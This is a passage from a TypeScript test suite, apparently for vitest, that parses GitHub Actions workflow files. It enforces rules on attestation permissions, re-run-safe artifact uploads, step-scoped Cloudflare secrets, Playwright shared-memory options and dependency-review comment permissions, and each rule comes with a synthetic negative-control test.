      'missing pinned 64-hex SHA-256 digest',
      'missing sha256sum -c / --check verification',
    ])
    expect(checks[7]?.reasons).toEqual([
      'missing pinned 64-hex SHA-256 digest',
      'missing sha256sum -c / --check verification',
    ])
    expect(checks[8]?.reasons).toEqual([
      'missing pinned 64-hex SHA-256 digest',
      'missing sha256sum -c / --check verification',
    ])
    expect(checks[9]?.reasons).toEqual([
      'missing pinned 64-hex SHA-256 digest',
      'missing sha256sum -c / --check verification',
    ])
  })

  /**
   * TWENTIETH RULE — release artifacts are attested in an isolated, secret-free job,
   * and top-level workflow permissions never grant `id-token: write` or `attestations: write`.
   *
   * `deploy` and `deploy-shrink` hold production Cloudflare tokens (`environment: production`),
   * so they must never receive OIDC token minting or attestation write permissions. Instead,
   * `attest-release` runs post-deploy on `main` with no `environment: production` and attests
   * the Worker bundles (SLSA provenance and CycloneDX SBOM via `actions/attest`) and the
   * shrink container image (SLSA provenance).
   */
  function topLevelAttestationWriteOffenders(source: string): string[] {
    const hasTopLevel = /^permissions:\s*$/m.test(source)
    if (!hasTopLevel) return []
    const block = source.split(/^permissions:\s*$/m)[1] ?? ''
    const body = block.split(/\n(?=\S)/)[0] ?? ''
    const found: string[] = []
    if (/^\s+id-token:\s*write\b/m.test(body))
      found.push('top-level permissions grants id-token: write')
    if (/^\s+attestations:\s*write\b/m.test(body))
      found.push('top-level permissions grants attestations: write')
    return found
  }

  function releaseAttestationOffenders(ciSource: string): string[] {
    const offenders: string[] = []
    const jobs = jobBlocks(ciSource)

    for (const deployJob of ['deploy', 'deploy-shrink']) {
      const block = jobs.get(deployJob) ?? ''
      if (/^\s+id-token:\s*write\b/m.test(block)) {
        offenders.push(`${deployJob} must not grant id-token: write`)
      }
      if (/^\s+attestations:\s*write\b/m.test(block)) {
        offenders.push(`${deployJob} must not grant attestations: write`)
      }
    }

    const attest = jobs.get('attest-release')
    if (!attest) {
      offenders.push('ci.yml is missing the isolated attest-release job')
      return offenders
    }
    if (/^\s+environment:/m.test(attest)) {
      offenders.push('attest-release must not declare environment: production')
    }
    if (!/^\s+id-token:\s*write\b/m.test(attest)) {
      offenders.push('attest-release must declare id-token: write at job level')
    }
    if (!/^\s+attestations:\s*write\b/m.test(attest)) {
      offenders.push('attest-release must declare attestations: write at job level')
    }
    if (!/uses:\s*actions\/attest-build-provenance@/.test(attest)) {
      offenders.push('attest-release must call actions/attest-build-provenance')
    }
    if (/uses:\s*actions\/attest-sbom@/.test(attest)) {
      offenders.push('attest-release must not use deprecated actions/attest-sbom')
    }
    if (/^\s+subject-path:.*sbom\.cdx\.json/m.test(attest)) {
      offenders.push('attest-release must not pass sbom.cdx.json as subject-path')
    }
    const attestSteps = attest
      .split(/^ {6}- /m)
      .slice(1)
      .filter((step) => /uses:\s*actions\/attest@/.test(step))
    if (attestSteps.length === 0) {
      offenders.push('attest-release must call actions/attest for SBOM attestation')
    } else if (
      !attestSteps.some(
        (step) =>
          /^\s+sbom-path:.*sbom\.cdx\.json/m.test(step) &&
          /^\s+subject-checksums:.*workers\.sha256/m.test(step),
      )
    ) {
      offenders.push(
        'attest-release actions/attest step must bind sbom-path to subject-checksums (workers.sha256)',
      )
    }
    return offenders
  }

  it('attests release artifacts in an isolated job and keeps top-level permissions free of attestation writes', async () => {
    const offenders: string[] = []
    for (const file of await workflowFiles()) {
      for (const problem of topLevelAttestationWriteOffenders(read(file))) {
        offenders.push(`${file}: ${problem}`)
      }
    }
    for (const problem of releaseAttestationOffenders(read('ci.yml'))) {
      offenders.push(`ci.yml: ${problem}`)
    }
    expect(offenders, offenders.join('\n')).toEqual([])
  })

  it('the release-attestation rule can actually fail (negative control)', () => {
    const leakyTopLevel = [
      'permissions:',
      '  contents: read',
      '  id-token: write',
      '  attestations: write',
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-26.04',
    ].join('\n')
    expect(topLevelAttestationWriteOffenders(leakyTopLevel)).toEqual([
      'top-level permissions grants id-token: write',
      'top-level permissions grants attestations: write',
    ])
    expect(
      topLevelAttestationWriteOffenders('permissions:\n  contents: read\njobs:\n  a:\n'),
    ).toEqual([])

    const brokenCi = [
      'jobs:',
      '  deploy:',
      '    permissions:',
      '      contents: read',
      '      id-token: write',
      '    steps:',
      '      - run: echo deploy',
      '  deploy-shrink:',
      '    permissions:',
      '      contents: read',
      '      attestations: write',
      '    steps:',
      '      - run: echo shrink',
      '  attest-release:',
      '    environment: production',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo missing actions',
    ].join('\n')
    expect(releaseAttestationOffenders(brokenCi)).toEqual([
      'deploy must not grant id-token: write',
      'deploy-shrink must not grant attestations: write',
      'attest-release must not declare environment: production',
      'attest-release must declare id-token: write at job level',
      'attest-release must declare attestations: write at job level',
      'attest-release must call actions/attest-build-provenance',
      'attest-release must call actions/attest for SBOM attestation',
    ])

    const deprecatedSbomCi = [
      'jobs:',
      '  deploy:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo deploy',
      '  deploy-shrink:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo shrink',
      '  attest-release:',
      '    permissions:',
      '      contents: read',
      '      id-token: write',
      '      attestations: write',
      '    steps:',
      '      - uses: actions/attest-build-provenance@v4.2.2',
      '      - uses: actions/attest-sbom@v4.1.0',
      '        with:',
      '          subject-path: /tmp/attest/sbom.cdx.json',
      '          sbom-path: /tmp/attest/sbom.cdx.json',
    ].join('\n')
    expect(releaseAttestationOffenders(deprecatedSbomCi)).toEqual([
      'attest-release must not use deprecated actions/attest-sbom',
      'attest-release must not pass sbom.cdx.json as subject-path',
      'attest-release must call actions/attest for SBOM attestation',
    ])

    const selfReferentialAttestCi = [
      'jobs:',
      '  deploy:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo deploy',
      '  deploy-shrink:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo shrink',
      '  attest-release:',
      '    permissions:',
      '      contents: read',
      '      id-token: write',
      '      attestations: write',
      '    steps:',
      '      - uses: actions/attest-build-provenance@v4.2.2',
      '      - uses: actions/attest@v4.2.1',
      '        with:',
      '          subject-path: /tmp/attest/sbom.cdx.json',
      '          sbom-path: /tmp/attest/sbom.cdx.json',
    ].join('\n')
    expect(releaseAttestationOffenders(selfReferentialAttestCi)).toEqual([
      'attest-release must not pass sbom.cdx.json as subject-path',
      'attest-release actions/attest step must bind sbom-path to subject-checksums (workers.sha256)',
    ])

    const fixedCi = [
      'jobs:',
      '  deploy:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo deploy',
      '  deploy-shrink:',
      '    permissions:',
      '      contents: read',
      '    steps:',
      '      - run: echo shrink',
      '  attest-release:',
      '    permissions:',
      '      contents: read',
      '      id-token: write',
      '      attestations: write',
      '    steps:',
      '      - uses: actions/attest-build-provenance@v4.2.2',
      '      - uses: actions/attest@v4.2.1',
      '        with:',
      '          subject-checksums: /tmp/attest/workers.sha256',
      '          sbom-path: /tmp/attest/sbom.cdx.json',
    ].join('\n')
    expect(releaseAttestationOffenders(fixedCi)).toEqual([])
  })

  /**
   * TWENTY-FIRST RULE, added 2026-12-15 — every `actions/upload-artifact` step must be
   * safe to re-run.
   *
   * Re-running a failed job in the same workflow run re-uploads its artifacts. Without
   * `overwrite: true` (or `${{ github.run_attempt }}` in `with.name`), GitHub's artifact
   * service rejects the second upload with `409 Conflict`, turning a recovery re-run of
   * a deploy-gating job, nightly backup, or Scorecard scan into a fresh failure (or
   * silently discarding updated reports under `continue-on-error: true`).
   */
  type ArtifactUpload = {
    line: number
    name: string
    overwrite: boolean
    hasRunAttempt: boolean
  }

  function artifactUploadSteps(source: string): ArtifactUpload[] {
    const lines = source.split('\n')
    const uploads: ArtifactUpload[] = []

    for (let i = 0; i < lines.length; i++) {
      const line = lines[i] ?? ''
      if (line.trimStart().startsWith('#')) continue
      const match = /^(\s*)(-\s+)?uses:\s*actions\/upload-artifact@/.exec(line)
      if (!match) continue

      const uploadLine = i + 1
      let stepStart = i
      let stepDashIndent = match[1]?.length ?? 0
      if (!match[2]) {
        const usesIndent = stepDashIndent
        for (let k = i - 1; k >= 0; k--) {
          const prev = lines[k] ?? ''
          if (prev.trim() === '' || prev.trimStart().startsWith('#')) continue
          const prevIndent = prev.search(/\S/)
          if (prevIndent < usesIndent) {
            stepStart = k
            stepDashIndent = prevIndent
            break
          }
        }
      }

      let withIndent: number | null = null
      let withKeyIndent: number | null = null
      let name = ''
      let overwrite = false
      let hasRunAttempt = false

      for (let j = stepStart; j < lines.length; j++) {
        const cur = lines[j] ?? ''
        if (cur.trim() === '' || cur.trimStart().startsWith('#')) continue
        const curIndent = cur.search(/\S/)
        if (j > stepStart && curIndent <= stepDashIndent) break

        if (withIndent !== null && curIndent <= withIndent) {
          withIndent = null
          withKeyIndent = null
        }

        if (withIndent === null) {
          const withMatch = /^(\s*)(?:-\s+)?with:\s*(?:#.*)?$/.exec(cur)
          if (withMatch) {
            withIndent = curIndent + (cur.trimStart().startsWith('- ') ? 2 : 0)
            withKeyIndent = null
          }
          continue
        }

        if (withKeyIndent === null) withKeyIndent = curIndent
        if (curIndent !== withKeyIndent) continue

        const clean = cur.replace(/\s+#.*$/, '')
        const nameMatch = /^\s*name:\s*(.+?)\s*$/.exec(clean)
        if (nameMatch?.[1]) {
          name = nameMatch[1]
          if (/\$\{\{[^}]*\bgithub\.run_attempt\b[^}]*\}\}/.test(name)) {
            hasRunAttempt = true
          }
        }
        if (/^\s*overwrite:\s*['"]?true['"]?\s*$/.test(clean)) {
          overwrite = true
        }
      }

      uploads.push({ line: uploadLine, name, overwrite, hasRunAttempt })
    }

    return uploads
  }

  it('makes every actions/upload-artifact step safe to re-run (overwrite: true or github.run_attempt)', async () => {
    const offenders: string[] = []
    let seen = 0

    for (const file of await workflowFiles()) {
      for (const upload of artifactUploadSteps(read(file))) {
        seen++
        if (!upload.overwrite && !upload.hasRunAttempt) {
          offenders.push(
            `${file}:${upload.line} upload "${upload.name || '(unnamed)'}" sets neither overwrite: true nor github.run_attempt`,
          )
        }
      }
    }

    expect(seen, 'no actions/upload-artifact step was parsed out of any workflow').toBeGreaterThan(
      0,
    )
    expect(
      offenders,
      'Re-running a failed job triggers 409 Conflict on static-named artifact uploads.\n' +
        'Add `overwrite: true` (or include github.run_attempt in `with.name`).\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the upload-artifact re-run safety rule can actually fail (negative control)', () => {
    const unsafeOf = (source: string) =>
      artifactUploadSteps(source)
        .filter((u) => !u.overwrite && !u.hasRunAttempt)
        .map(({ line, name }) => ({ line, name }))

    const RUN_ID = `$${'{{'} github.run_id }}`
    const RUN_ATTEMPT = `$${'{{'} github.run_attempt }}`

    const synthetic = [
      'jobs:',
      '  test:',
      '    steps:',
      '      - name: Unsafe upload',
      '        uses: actions/upload-artifact@v7.0.2',
      '        with:',
      `          name: static-${RUN_ID}`,
      '          path: out/',
      '          # overwrite: true',
      '      - uses: actions/upload-artifact@v7.0.2',
      '        with:',
      `          name: explicit-false-${RUN_ID}`,
      '          path: out/',
      '          overwrite: false',
      '      - name: Safe with overwrite',
      '        uses: actions/upload-artifact@v7.0.2',
      '        with:',
      `          name: overwritten-${RUN_ID}`,
      '          path: out/',
      '          overwrite: true # prevents 409 Conflict on re-runs',
      '      - name: Safe with run_attempt',
      '        uses: actions/upload-artifact@v7.0.2',
      '        with:',
      `          name: attempt-${RUN_ID}-${RUN_ATTEMPT}`,
      '          path: out/',
    ].join('\n')

    expect(artifactUploadSteps(synthetic)).toHaveLength(4)
    expect(unsafeOf(synthetic)).toEqual([
      { line: 5, name: `static-${RUN_ID}` },
      { line: 10, name: `explicit-false-${RUN_ID}` },
    ])
  })

  /**
   * TWENTY-SECOND RULE — Cloudflare secrets (`CLOUDFLARE_*`) must be scoped to the
   * individual steps that call Cloudflare APIs, never declared in a job-level `env:` block.
   *
   * A job-level `env:` exposes production credentials to every step in the job, including
   * `harden-runner`, `actions/checkout`, `actions/setup-node`, and `pnpm install`.
   * Step-level `env:` keeps the token out of setup and offline steps.
   */
  type JobLevelCloudflareSecret = {
    job: string
    line: number
    secret: string
  }

  function jobLevelCloudflareSecrets(source: string): JobLevelCloudflareSecret[] {
    const lines = source.split('\n')
    const jobsAt = lines.findIndex((l) => /^jobs:\s*$/.test(l))
    if (jobsAt === -1) return []

    const found: JobLevelCloudflareSecret[] = []
    let job: string | null = null
    let open: { indent: number; key: string }[] = []
    let block: { indent: number; inJobEnv: boolean } | null = null

    const collect = (text: string, line: number) => {
      if (job === null) return
      const withoutComment = text.replace(/\s+#.*$/, '')
      for (const expr of withoutComment.matchAll(/\$\{\{([\s\S]*?)\}\}/g)) {
        for (const ref of (expr[1] ?? '').matchAll(
          /\bsecrets\s*(?:\.\s*(\w+)|\[\s*['"]([^'"]+)['"]\s*\])/g,
        )) {
          const secret = ref[1] ?? ref[2] ?? ''
          if (secret.startsWith('CLOUDFLARE_')) {
            found.push({ job, line, secret })
          }
        }
      }
    }

    const inJobEnv = () => open.length === 1 && open[0]?.key === 'env'

    for (let i = jobsAt + 1; i < lines.length; i++) {
      const line = lines[i] ?? ''
      if (line.trim() !== '' && !/^\s/.test(line)) break
      const header = /^ {2}([A-Za-z_][\w-]*):\s*$/.exec(line)
      if (header) {
        job = header[1] ?? null
        open = []
        block = null
        continue
      }
      if (job === null || line.trim() === '') continue

      const indent = line.search(/\S/)
      if (block) {
        if (indent > block.indent) {
          if (block.inJobEnv) collect(line, i + 1)
          continue
        }
        block = null
      }
      if (line.trimStart().startsWith('#')) continue

      const m = /^(\s*)(-\s+)?([\w.-]+):(?:\s+(.*?))?\s*$/.exec(line)
      if (!m) {
        if (inJobEnv()) collect(line, i + 1)
        continue
      }
      const keyIndent = indent + (m[2]?.length ?? 0)
      while ((open.at(-1)?.indent ?? -1) >= keyIndent) open.pop()
      const key = m[3] ?? ''
      const value = (m[4] ?? '').replace(/\s+#.*$/, '')

      const isJobEnvLine = inJobEnv() || (open.length === 0 && key === 'env')
      if (isJobEnvLine) collect(line, i + 1)
      if (/^[|>]/.test(value)) {
        block = { indent: keyIndent, inJobEnv: isJobEnvLine }
      } else if (value === '' || (value.startsWith('{') && !value.includes('}'))) {
        open.push({ indent: keyIndent, key })
      }
    }

    return found
  }

  it('scopes Cloudflare secrets to step-level env: blocks rather than job-level env:', async () => {
    const offenders: string[] = []
    let scanned = 0

    for (const file of await workflowFiles()) {
      scanned++
      for (const hit of jobLevelCloudflareSecrets(read(file))) {
        offenders.push(
          `${file}:${hit.line} job "${hit.job}" declares secrets.${hit.secret} in a job-level env: block`,
        )
      }
    }

    expect(scanned, 'no workflow files were scanned').toBeGreaterThan(0)
    expect(
      offenders,
      'Cloudflare secrets must be scoped to the individual steps that call Cloudflare APIs,\n' +
        'not declared in a job-level env: block where setup actions can read them.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the job-level Cloudflare secret rule can actually fail (negative control)', () => {
    const TOKEN = `$${'{{'} secrets.CLOUDFLARE_API_TOKEN }}`
    const ACCOUNT = `$${'{{'} secrets['CLOUDFLARE_ACCOUNT_ID'] }}`
    const OTHER = `$${'{{'} secrets.SENTRY_AUTH_TOKEN }}`

    const synthetic = [
      'jobs:',
      '  bad-multiline:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    env:',
      `      # Comment mentioning ${TOKEN} is ignored`,
      `      CLOUDFLARE_API_TOKEN: ${TOKEN}`,
      `      CF_ACCOUNT: ${ACCOUNT}`,
      `      SENTRY_AUTH_TOKEN: ${OTHER}`,
      '    steps:',
      '      - name: step with own env',
      '        env:',
      `          CLOUDFLARE_API_TOKEN: ${TOKEN}`,
      '        run: echo ok',
      '  bad-inline:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      `    env: { CLOUDFLARE_API_TOKEN: "${TOKEN}" }`,
      '    steps:',
      '      - run: echo ok',
      '  good-step-scoped:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    env:',
      '      NODE_ENV: production',
      '    steps:',
      '      - name: probe',
      '        env:',
      `          CLOUDFLARE_API_TOKEN: ${TOKEN}`,
      `          CLOUDFLARE_ACCOUNT_ID: ${ACCOUNT}`,
      '        run: node scripts/r2-budget-probe.mjs',
    ].join('\n')

    expect(jobLevelCloudflareSecrets(synthetic)).toEqual([
      { job: 'bad-multiline', line: 7, secret: 'CLOUDFLARE_API_TOKEN' },
      { job: 'bad-multiline', line: 8, secret: 'CLOUDFLARE_ACCOUNT_ID' },
      { job: 'bad-inline', line: 18, secret: 'CLOUDFLARE_API_TOKEN' },
    ])
  })

  /**
   * TWENTY-THIRD RULE, added 2026-12-18 — every Playwright `container:` block must set
   * `options:` with `--ipc=host` or `--shm-size=` so browsers do not exhaust Docker's
   * default 64 MiB `/dev/shm` under parallel workers (e.g. Firefox `Page crashed` in
   * `e2e-shard`).
   */
  type PlaywrightContainerShm = {
    job: string
    line: number
    image: string
    options: string | null
    hasShm: boolean
  }

  function playwrightContainerShm(source: string): PlaywrightContainerShm[] {
    const lines = source.split('\n')
    const jobsAt = lines.findIndex((l) => /^jobs:\s*$/.test(l))
    if (jobsAt === -1) return []

    const found: PlaywrightContainerShm[] = []
    let job: string | null = null
    let container: { line: number; image: string | null; options: string | null } | null = null
    let optionsBlockIndent: number | null = null

    const hasShmFlag = (opts: string | null): boolean => {
      if (!opts) return false
      return (
        /(?:^|\s)--ipc(?:=|\s+)host(?:\s|$)/.test(opts) ||
        /(?:^|\s)--shm-size(?:=|\s+)\S+/.test(opts)
      )
    }

    const flush = () => {
      if (job && container?.image && /playwright:/i.test(container.image)) {
        found.push({
          job,
          line: container.line,
          image: container.image,
          options: container.options,
          hasShm: hasShmFlag(container.options),
        })
      }
      container = null
      optionsBlockIndent = null
    }

    const stripScalar = (raw: string): string => {
      const noComment = raw.replace(/\s+#.*$/, '').trim()
      if (
        (noComment.startsWith('"') && noComment.endsWith('"')) ||
        (noComment.startsWith("'") && noComment.endsWith("'"))
      ) {
        return noComment.slice(1, -1).trim()
      }
      return noComment
    }

    for (let i = jobsAt + 1; i < lines.length; i++) {
      const line = lines[i] ?? ''
      if (line.trim() !== '' && !/^\s/.test(line)) break

      const jobHeader = /^ {2}([A-Za-z_][\w-]*):\s*$/.exec(line)
      if (jobHeader) {
        flush()
        job = jobHeader[1] ?? null
        continue
      }
      if (job === null || line.trim() === '') continue

      const indent = line.search(/\S/)
      if (optionsBlockIndent !== null) {
        if (indent > optionsBlockIndent) {
          if (container && !line.trimStart().startsWith('#')) {
            const chunk = line.trim().replace(/\s+#.*$/, '')
            container.options = container.options ? `${container.options} ${chunk}` : chunk
          }
          continue
        }
        optionsBlockIndent = null
      }

      if (line.trimStart().startsWith('#')) continue

      if (container !== null && indent <= 4) {
        flush()
      }

      const containerLine = /^ {4}container:(?:\s+(.*?))?\s*$/.exec(line)
      if (containerLine) {
        const inlineImage = stripScalar(containerLine[1] ?? '')
        if (inlineImage !== '') {
          container = { line: i + 1, image: inlineImage, options: null }
          flush()
        } else {
          container = { line: i + 1, image: null, options: null }
        }
        continue
      }

      if (container !== null && indent >= 6) {
        const imgMatch = /^ {6}image:\s*(.+)$/.exec(line)
        if (imgMatch?.[1]) {
          container.image = stripScalar(imgMatch[1])
          continue
        }
        const optMatch = /^ {6}options:(?:\s*(.*?))?\s*$/.exec(line)
        if (optMatch) {
          const val = stripScalar(optMatch[1] ?? '')
          if (/^[|>]/.test(val)) {
            container.options = ''
            optionsBlockIndent = 6
          } else {
            container.options = val
          }
        }
      }
    }

    flush()
    return found
  }

  it('gives every Playwright container full shared-memory headroom (--ipc=host or --shm-size=)', async () => {
    const offenders: string[] = []
    let checked = 0

    for (const file of await workflowFiles()) {
      for (const container of playwrightContainerShm(read(file))) {
        checked++
        if (!container.hasShm) {
          offenders.push(
            `${file}:${container.line} job "${container.job}" Playwright container lacks --ipc=host or --shm-size= in container.options`,
          )
        }
      }
    }

    expect(
      checked,
      'Expected at least four Playwright container blocks across .github/workflows/ —\n' +
        'either containers were removed or the parser stopped seeing them.',
    ).toBeGreaterThanOrEqual(4)
    expect(
      offenders,
      'Playwright containers run with Docker’s default 64 MiB /dev/shm unless container.options\n' +
        'sets --ipc=host or --shm-size=, causing parallel browser workers to crash.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the Playwright container shared-memory rule can actually fail (negative control)', () => {
    const synthetic = [
      'jobs:',
      '  missing-options:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '    steps:',
      '      - run: echo ok',
      '  commented-options:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '      # options: --ipc=host',
      '    steps:',
      '      - run: echo ok',
      '  wrong-options:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '      options: --cpus=2',
      '    steps:',
      '      - run: echo ok',
      '  shorthand-image:',
      '    runs-on: ubuntu-26.04',
      '    container: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '    steps:',
      '      - run: echo ok',
      '  good-ipc:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '      options: --ipc=host',
      '    steps:',
      '      - run: echo ok',
      '  good-shm:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: mcr.microsoft.com/playwright:v1.65.2-noble@sha256:abc',
      '      options: "--shm-size=2g --init"',
      '    steps:',
      '      - run: echo ok',
      '  non-playwright:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: node:26-bookworm',
      '    steps:',
      '      - run: echo ok',
    ].join('\n')

    const parsed = playwrightContainerShm(synthetic)
    expect(parsed).toHaveLength(6)
    expect(parsed.filter((c) => !c.hasShm).map(({ job, line }) => ({ job, line }))).toEqual([
      { job: 'missing-options', line: 4 },
      { job: 'commented-options', line: 10 },
      { job: 'wrong-options', line: 17 },
      { job: 'shorthand-image', line: 24 },
    ])
    expect(parsed.filter((c) => c.hasShm).map((c) => c.job)).toEqual(['good-ipc', 'good-shm'])
  })

  /**
   * TWENTY-FOURTH RULE, added 2026-12-18 — `actions/dependency-review-action` with
   * `comment-summary-in-pr: always` or `on-failure` calls the GitHub API to post a PR
   * comment, which requires `pull-requests: write`. Under read-only permissions (or on
   * fork PRs, where GitHub always issues a read-only token), a failing review triggers
   * HTTP 403 `Resource not accessible by integration`. A job-level `permissions:` block
   * replaces the workflow-level block, so effective `pull-requests` permission is
   * resolved from the job first and falls back to top-level `permissions:` only when
   * the job declares none.
   */
  function pullRequestsPermission(permissionsNode: unknown): string {
    if (isScalar(permissionsNode) && typeof permissionsNode.value === 'string') {
      const value = permissionsNode.value.trim().toLowerCase()
      if (value === 'write-all') return 'write'
      if (value === 'read-all') return 'read'
      return value
    }
    if (isMap(permissionsNode)) {
      const prNode = permissionsNode.get('pull-requests', true)
      if (isScalar(prNode) && typeof prNode.value === 'string') {
        return prNode.value.trim().toLowerCase()
      }
      return 'none'
    }
    return 'none'
  }

  function dependencyReviewCommentOffenders(
    file: string,
    source: string,
  ): { checked: number; offenders: string[] } {
    const { doc, lineCounter } = parseWorkflowDoc(source)
    const root = doc.contents
    if (!isMap(root)) return { checked: 0, offenders: [] }

    const topPrPermission = root.has('permissions')
      ? pullRequestsPermission(root.get('permissions', true))
      : 'none'

    const jobsNode = root.get('jobs', true)
    if (!isMap(jobsNode)) return { checked: 0, offenders: [] }

    let checked = 0
    const offenders: string[] = []

    for (const jobPair of jobsNode.items) {
      if (!isPair(jobPair) || !isScalar(jobPair.key) || !isMap(jobPair.value)) continue
      const job = String(jobPair.key.value)
      const effectivePrPermission = jobPair.value.has('permissions')
        ? pullRequestsPermission(jobPair.value.get('permissions', true))
        : topPrPermission

      const stepsNode = jobPair.value.get('steps', true)
      if (!isSeq(stepsNode)) continue

      for (const item of stepsNode.items) {
        if (!isMap(item)) continue
        const usesNode = item.get('uses', true)
        if (!isScalar(usesNode) || typeof usesNode.value !== 'string') continue
        if (!usesNode.value.trim().startsWith('actions/dependency-review-action@')) continue

        checked++
        const withNode = item.get('with', true)
        const rawComment = isMap(withNode) ? withNode.get('comment-summary-in-pr') : undefined
        const commentMode =
          typeof rawComment === 'string'
            ? rawComment.trim().toLowerCase()
            : typeof rawComment === 'boolean'
              ? rawComment
                ? 'always'
                : 'never'
              : 'never'

        const needsWrite = commentMode === 'always' || commentMode === 'on-failure'
        if (needsWrite && effectivePrPermission !== 'write') {
          offenders.push(
            `${file}:${lineOf(usesNode, lineCounter)} job "${job}" sets comment-summary-in-pr: ${commentMode} with effective pull-requests: ${effectivePrPermission} (requires pull-requests: write or comment-summary-in-pr: never)`,
          )
        }
      }
    }

    return { checked, offenders }
  }

  it('never enables dependency-review PR comments without pull-requests: write', async () => {
    const offenders: string[] = []
    let checked = 0

    for (const file of await workflowFiles()) {
      const result = dependencyReviewCommentOffenders(file, read(file))
      checked += result.checked
      offenders.push(...result.offenders)
    }

    expect(
      checked,
      'Expected at least one actions/dependency-review-action step across .github/workflows/ —\n' +
        'either the step was removed or the parser stopped seeing it.',
    ).toBeGreaterThanOrEqual(1)
    expect(
      offenders,
      'actions/dependency-review-action with comment-summary-in-pr: always|on-failure fails with\n' +
        'HTTP 403 unless the job has pull-requests: write. Set comment-summary-in-pr: never and\n' +
        'read findings from GITHUB_STEP_SUMMARY instead.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the dependency-review PR comment permission rule can actually fail (negative control)', () => {
    const readOnlyTop = [
      'permissions:',
      '  contents: read',
      '  pull-requests: read',
      'jobs:',
      '  job-read-on-failure:',
      '    permissions:',
      '      contents: read',
      '      pull-requests: read',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: on-failure',
      '  inherited-read-always:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: always',
      '  good-never:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: never',
      '  good-default:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '  good-job-write:',
      '    permissions:',
      '      contents: read',
      '      pull-requests: write',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: on-failure',
    ].join('\n')

    const readOnlyResult = dependencyReviewCommentOffenders('synthetic-read.yml', readOnlyTop)
    expect(readOnlyResult.checked).toBe(5)
    expect(readOnlyResult.offenders).toEqual([
      'synthetic-read.yml:11 job "job-read-on-failure" sets comment-summary-in-pr: on-failure with effective pull-requests: read (requires pull-requests: write or comment-summary-in-pr: never)',
      'synthetic-read.yml:17 job "inherited-read-always" sets comment-summary-in-pr: always with effective pull-requests: read (requires pull-requests: write or comment-summary-in-pr: never)',
    ])

    const writeTop = [
      'permissions:',
      '  contents: read',
      '  pull-requests: write',
      'jobs:',
      '  job-override-drops-pr:',
      '    permissions:',
      '      contents: read',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: on-failure',
      '  inherited-write-always:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - uses: actions/dependency-review-action@v5.0.1',
      '        with:',
      '          comment-summary-in-pr: always',
    ].join('\n')

    const writeTopResult = dependencyReviewCommentOffenders('synthetic-write.yml', writeTop)
    expect(writeTopResult.checked).toBe(2)
    expect(writeTopResult.offenders).toEqual([
      'synthetic-write.yml:10 job "job-override-drops-pr" sets comment-summary-in-pr: on-failure with effective pull-requests: none (requires pull-requests: write or comment-summary-in-pr: never)',
    ])
  })
})
